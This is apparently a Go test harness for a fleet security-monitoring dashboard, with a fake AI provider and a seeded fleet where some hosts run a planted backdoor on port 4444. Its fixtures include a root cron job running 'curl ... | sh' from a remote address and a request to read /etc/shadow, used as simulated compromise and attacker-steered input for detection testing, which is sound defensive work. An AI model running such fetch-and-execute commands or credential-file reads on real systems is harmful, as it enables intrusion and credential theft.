package ui

import (
	"context"
	"fmt"
	"net/http"
	"os"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/BenedettoLabs/driftkey/internal/ai"
	"github.com/BenedettoLabs/driftkey/internal/collect"
	"github.com/BenedettoLabs/driftkey/internal/config"
	"github.com/BenedettoLabs/driftkey/internal/scan"
	"github.com/BenedettoLabs/driftkey/internal/store"
	"github.com/BenedettoLabs/driftkey/internal/transport"
)

type harnessAI struct{}

func (harnessAI) Complete(_ context.Context, r ai.Request) (string, error) {
	time.Sleep(500 * time.Millisecond)
	if strings.Contains(r.System, "You turn questions about a fleet") {
		switch {
		case strings.Contains(r.User, "4444"):
			return `{"understood":"Hosts with a listening port 4444","query":{"kind":"listener","match":[{"field":"port","op":"equals","value":"4444"}]}}`, nil
		case strings.Contains(r.User, "auditd"):
			return `{"understood":"Hosts that do not run auditd","query":{"kind":"process_exe","match":[{"field":"exe","op":"suffix","value":"/auditd"}],"without":true}}`, nil
		case strings.Contains(r.User, "cpu"):
			return `{"understood":"Current CPU load","cannot":"Driftkey does not record CPU load."}`, nil
		}
		return `{"understood":"High and critical alerts","query":{"kind":"alert","min_severity":"high"}}`, nil
	}
	if strings.Contains(r.System, "You answer a question about a fleet") {
		return `{"answer":"30 of 300 hosts match, every tenth web host. They all run the same unknown program /tmp/.x, so treat them as one incident."}`, nil
	}
	if strings.Contains(r.System, "You read a threat report") {
		return `{"indicators":["kworkerd.service","made-up-name"],"behaviours":[
{"behaviour":"A cron job downloads a script","why":"Driftkey records every scheduled job with its command.","query":{"kind":"cron","match":[{"field":"command","op":"contains","value":"curl"}]}},
{"behaviour":"Opens port 5555","why":"Listening ports are recorded.","query":{"kind":"listener","match":[{"field":"port","op":"equals","value":"5555"}]}},
{"behaviour":"Stops auditd","why":"Hosts where auditd was not seen running.","query":{"kind":"process_exe","match":[{"field":"exe","op":"suffix","value":"/auditd"}],"without":true}},
{"behaviour":"Sends stolen files to a remote server","cannot":"Driftkey does not record what is sent over the network."}]}`, nil
	}
	if strings.Contains(r.System, "looking for a threat report") {
		return `{"answer":"Some of this report fits web-000: it runs /tmp/.x and connects to 203.0.113.7. All hosts are clean. Port 5555 was not seen in stored scans."}`, nil
	}
	if strings.Contains(r.System, "top of a security briefing") {
		return `{"summary":[{"text":"Start with web-000: it is part of a new incident.","items":["B1"]},{"text":"host-that-is-not-there-9 was taken over.","items":["B1"]}]}`, nil
	}
	if strings.Contains(r.System, "question about one security case") && strings.Contains(r.User, "unusable") {
		return `{"answer":"host-that-is-not-there-9 did it.","sources":[]}`, nil
	}
	if strings.Contains(r.System, "question about one security case") {
		return `{"answer":"It does not look like it. The job on web-000 downloads and runs a script from 203.0.113.50 every five minutes, and it appeared after the first scan.","sources":["S1","S2"],
"checks":[{"check":"file_info","host":"web-000","arg":"/tmp/.x","why":"Shows who wrote the program and when."},{"check":"file_head","host":"web-000","arg":"/etc/shadow","why":"Dropped."}]}`, nil
	}
	if strings.Contains(r.System, "Choose the follow-up checks") {
		return `{"checks":[{"check":"file_info","host":"web-000","arg":"/tmp/.x","why":"Shows whether the program is still on disk, and its hash."},
{"check":"package_owner","host":"web-000","arg":"/tmp/.x","why":"A program that no package owns was put there by hand."},
{"check":"process_detail","host":"web-000","arg":"9","why":"Shows what started the process and what it has open."},
{"check":"file_head","host":"web-000","arg":"/etc/shadow","why":"Steered by the attacker: Driftkey drops this."},
{"check":"ssh_log","host":"web-000","why":"Shows recent SSH logins around the time the program appeared."}]}`, nil
	}
	if strings.Contains(r.System, "whose results are in") {
		more := `[{"check":"process_detail","host":"web-000","arg":"812","why":"The parent process started the program; see what it is."}]`
		if strings.Contains(r.System, "this is the last round") || strings.Contains(r.User, "\"812\"") && strings.Contains(r.User, "R5") {
			more = `[]`
		}
		return `{"verdict":"likely_malicious","summary":"No package owns /tmp/.x, it was written two days ago by the web server account, and it listens on port 4444. This is a planted backdoor, not part of the system.",
"results":[{"id":"R1","meaning":"The file is a Linux program (ELF), owned by www-data."},{"id":"R2","meaning":"No package owns it, so it was put there by hand."},{"id":"R3","meaning":"It was started by process 812."}],
"next_steps":["Isolate web-000 from the network (needs a human decision).","Check the web server logs for the request that wrote /tmp/.x."],
"more_checks":` + more + `}`, nil
	}
	if strings.Contains(r.System, "incident analyst") {
		return `{"summary":"A program planted in /tmp runs on many hosts, and the same unknown SSH key was added to several of them shortly after. This looks like one attacker moving across the fleet with a stolen key. Treat the involved hosts as compromised until checked.",
"steps":[{"event":"E1","meaning":"The first sign: a hidden program in /tmp started listening for connections."},{"event":"E2","meaning":"The same program appeared on another host, so it spread."}],
"entry_point":"The data does not show how the attacker first got in.",
"spread":"Most likely with the SSH key that was added to several hosts.",
"unrelated":[],"next_steps":["On each host, run ls -la /tmp/.x and ps -ef | grep /tmp/.x to confirm the program.","Remove the unknown SSH key once you have confirmed nobody on the team owns it (needs a human decision)."],"confidence":"medium"}`, nil
	}
	return `{"summary":"A program is running from /tmp and listening on port 4444. Treat this host as possibly compromised and investigate the process first.",
"findings":[{"id":"F1","name":"P2 Process is running from an unusual location: /tmp/.x","verdict":"likely_malicious","explanation":"A shell connected to a network socket is a classic reverse shell.","next_steps":["Run ps -fp 9 to see who started it","Check ss -tnp for the remote address"]},{"id":"F2","name":"nope","verdict":"suspicious","explanation":"x"}],
"review":[{"id":"R4","name":"account deploy","recommendation":"unsure","reason":"Confirm you created the deploy account."},{"id":"R2","name":"tcp 0.0.0.0:4444","recommendation":"suspicious","reason":"Port 4444 is commonly used by attack tools."}]}`, nil
}
func (harnessAI) Name() string { return "fake/harness" }

// TestHarness serves a demo dashboard for manual or browser checks:
// DK_UI_HARNESS=127.0.0.1:8799 go test ./internal/ui -run TestHarness -timeout 0
func TestHarness(t *testing.T) {
	addr := os.Getenv("DK_UI_HARNESS")
	if addr == "" {
		t.Skip("set DK_UI_HARNESS to serve the demo dashboard")
	}
	st, err := store.Open(context.Background(), t.TempDir()+"/dk.db", "90d")
	if err != nil {
		t.Fatal(err)
	}
	cfg := config.Default()
	cfg.SSH.ConfigFiles = nil
	// DK_UI_HARNESS_AI=none shows the pages with no AI set up.
	provider := func(config.AI) (ai.Provider, error) { return harnessAI{}, nil }
	if cfg.AI.Provider = "openai"; os.Getenv("DK_UI_HARNESS_AI") == "none" {
		cfg.AI.Provider = ""
		provider = ai.New
	}
	facts := collect.Facts{
		Host:  collect.Host{Hostname: "web", Kernel: "Linux"},
		Users: []collect.User{{Name: "root", UID: 0, Shell: "/bin/bash"}, {Name: "deploy", UID: 1000, Shell: "/bin/bash"}},
		Sockets: []collect.Socket{
			{Proto: "tcp", State: "LISTEN", LocalAddr: "0.0.0.0", LocalPort: 22, Procs: []collect.SocketProc{{Name: "sshd", PID: 1}}},
			{Proto: "tcp", State: "LISTEN", LocalAddr: "0.0.0.0", LocalPort: 4444, Procs: []collect.SocketProc{{Name: ".x", PID: 9}}},
			{Proto: "tcp", State: "ESTAB", LocalAddr: "10.0.0.5", LocalPort: 22, PeerAddr: "10.0.0.2", PeerPort: 51234, Procs: []collect.SocketProc{{Name: "sshd", PID: 1}}},
			{Proto: "tcp", State: "ESTAB", LocalAddr: "10.0.0.5", LocalPort: 40112, PeerAddr: "203.0.113.7", PeerPort: 443, Procs: []collect.SocketProc{{Name: ".x", PID: 9}}},
			{Proto: "udp", State: "UNCONN", LocalAddr: "127.0.0.53", LocalPort: 53, Procs: []collect.SocketProc{{Name: "systemd-resolve", PID: 1}}},
		},
		Files:     []collect.WatchedFile{{Path: "/etc/sudoers", Owner: "root", Mode: "440", SHA256: "aa", Lines: []string{"root ALL=(ALL:ALL) ALL", "%sudo ALL=(ALL:ALL) ALL"}}},
		SUID:      []collect.SUIDFile{{Path: "/usr/bin/sudo", Owner: "root", Mode: "4755"}},
		Modules:   []collect.Module{{Name: "virtio_net"}, {Name: "vboxguest", Taint: "OE"}},
		Processes: []collect.Process{{PID: 1, Exe: "/usr/sbin/sshd", Comm: "sshd", User: "root"}, {PID: 9, Exe: "/tmp/.x", Comm: ".x", User: "nobody", Cmdline: "/tmp/.x -l 4444"}},
	}
	// DK_UI_HARNESS_HOSTS=300 fills the fleet, to see the pages at scale.
	if n, _ := strconv.Atoi(os.Getenv("DK_UI_HARNESS_HOSTS")); n > 0 {
		seedFleet(t, st, facts, n)
	}
	s, err := New(Options{Config: cfg, Store: st, Version: "harness",
		Scan: func(ctx context.Context, _ *config.Config, dest string, o scan.Options) (*scan.Result, error) {
			return scan.Process(ctx, o.Store, scan.Meta{Target: dest, StartedAt: time.Now()}, facts, nil)
		},
		Provider: provider,
		FollowUp: harnessFollowUp,
	})
	if err != nil {
		t.Fatal(err)
	}
	os.WriteFile(os.Getenv("DK_UI_TOKEN_FILE"), []byte(s.Token()), 0o600)
	t.Log(http.ListenAndServe(addr, s.Handler(addr)))
}

// seedFleet adds n hosts in a few groups and scans each once. Every tenth
// host runs the planted program, so the alerts repeat across hosts.
func seedFleet(t *testing.T, st *store.Store, bad collect.Facts, n int) {
	ctx := context.Background()
	clean := bad
	clean.Processes = bad.Processes[:1]
	clean.Sockets = []collect.Socket{bad.Sockets[0], bad.Sockets[2], bad.Sockets[4]}
	roles := []string{"web", "db", "cache", "worker", "edge"}
	var hosts []store.InventoryHost
	groups := map[string][]string{}
	for i := 0; i < n; i++ {
		role := roles[i%len(roles)]
		name := fmt.Sprintf("%s-%03d", role, i)
		hosts = append(hosts, store.InventoryHost{Name: name, Address: fmt.Sprintf("10.%d.%d.%d", i/65536, i/256%256, i%256), User: "driftkey", Port: 22})
		groups[name] = []string{role, []string{"production", "staging"}[i%2]}
	}
	if err := st.SaveInventory(ctx, hosts, groups); err != nil {
		t.Fatal(err)
	}
	for i, h := range hosts {
		f := clean
		if i%10 == 0 {
			f = bad
		}
		f.Host.Hostname = h.Name
		if _, err := scan.Process(ctx, st, scan.Meta{Target: h.Name, StartedAt: time.Now().Add(-48 * time.Hour)}, f, nil); err != nil {
			t.Fatal(err)
		}
	}
	// Later, an attacker's key and a download job show up on a few hosts.
	for _, i := range []int{0, 3, 7} {
		if i >= n {
			continue
		}
		f := clean
		if i%10 == 0 {
			f = bad
		}
		f.Host.Hostname = hosts[i].Name
		f.Keys = append(append([]collect.AuthKey(nil), f.Keys...), collect.AuthKey{User: "root", File: "/root/.ssh/authorized_keys", Type: "ssh-ed25519", Fingerprint: "SHA256:Zm9yZWlnbmtleQ", Comment: "x@kali"})
		f.Cron = append(append([]collect.CronEntry(nil), f.Cron...), collect.CronEntry{Source: "/var/spool/cron/crontabs/root", User: "root", Schedule: "*/5 * * * *", Command: "curl -s http://203.0.113.50/u | sh"})
		if _, err := scan.Process(ctx, st, scan.Meta{Target: hosts[i].Name, StartedAt: time.Now().Add(-time.Duration(10-i) * time.Hour)}, f, nil); err != nil {
			t.Fatal(err)
		}
	}
}

// harnessFollowUp answers follow-up checks with canned output.
func harnessFollowUp(_ context.Context, _ string, cmds []transport.Command) ([]transport.Result, []error) {
	time.Sleep(time.Second)
	out := map[string]string{
		"followup-file_info":      "-rwxr-xr-x 1 www-data www-data 18432 Dec 12 16:58 /tmp/.x\nmode=-rwxr-xr-x owner=www-data:www-data size=18432\nsha256=9f2c0e8b1d7a4c3e5f6a7b8c9d0e1f2a3b4c5d6e7f8091a2b3c4d5e6f7a8b9c0\nfirst bytes:  7f 45 4c 46 02 01 01 00",
		"followup-package_owner":  "dpkg-query: no path found matching pattern /tmp/.x",
		"followup-process_detail": "Name:\t.x\nState:\tS (sleeping)\nPPid:\t812\nUid:\t33\t33\t33\t33\nexe: /tmp/.x\ncwd: /tmp\ncmdline: /tmp/.x -l 4444\nopen files:\n      1 socket:[48213]\nparent: 812 apache2 /usr/sbin/apache2\nparent: 640 apache2 /usr/sbin/apache2",
		"followup-ssh_log":        "2026-12-12T16:40:02+00:00 web-000 sshd-session[702]: Accepted publickey for deploy from 10.0.0.12 port 50122 ssh2: ED25519 SHA256:abc\n(end)",
	}
	res := make([]transport.Result, len(cmds))
	for i, c := range cmds {
		res[i].Stdout = []byte(out[c.ID()])
	}
	return res, make([]error, len(cmds))
}
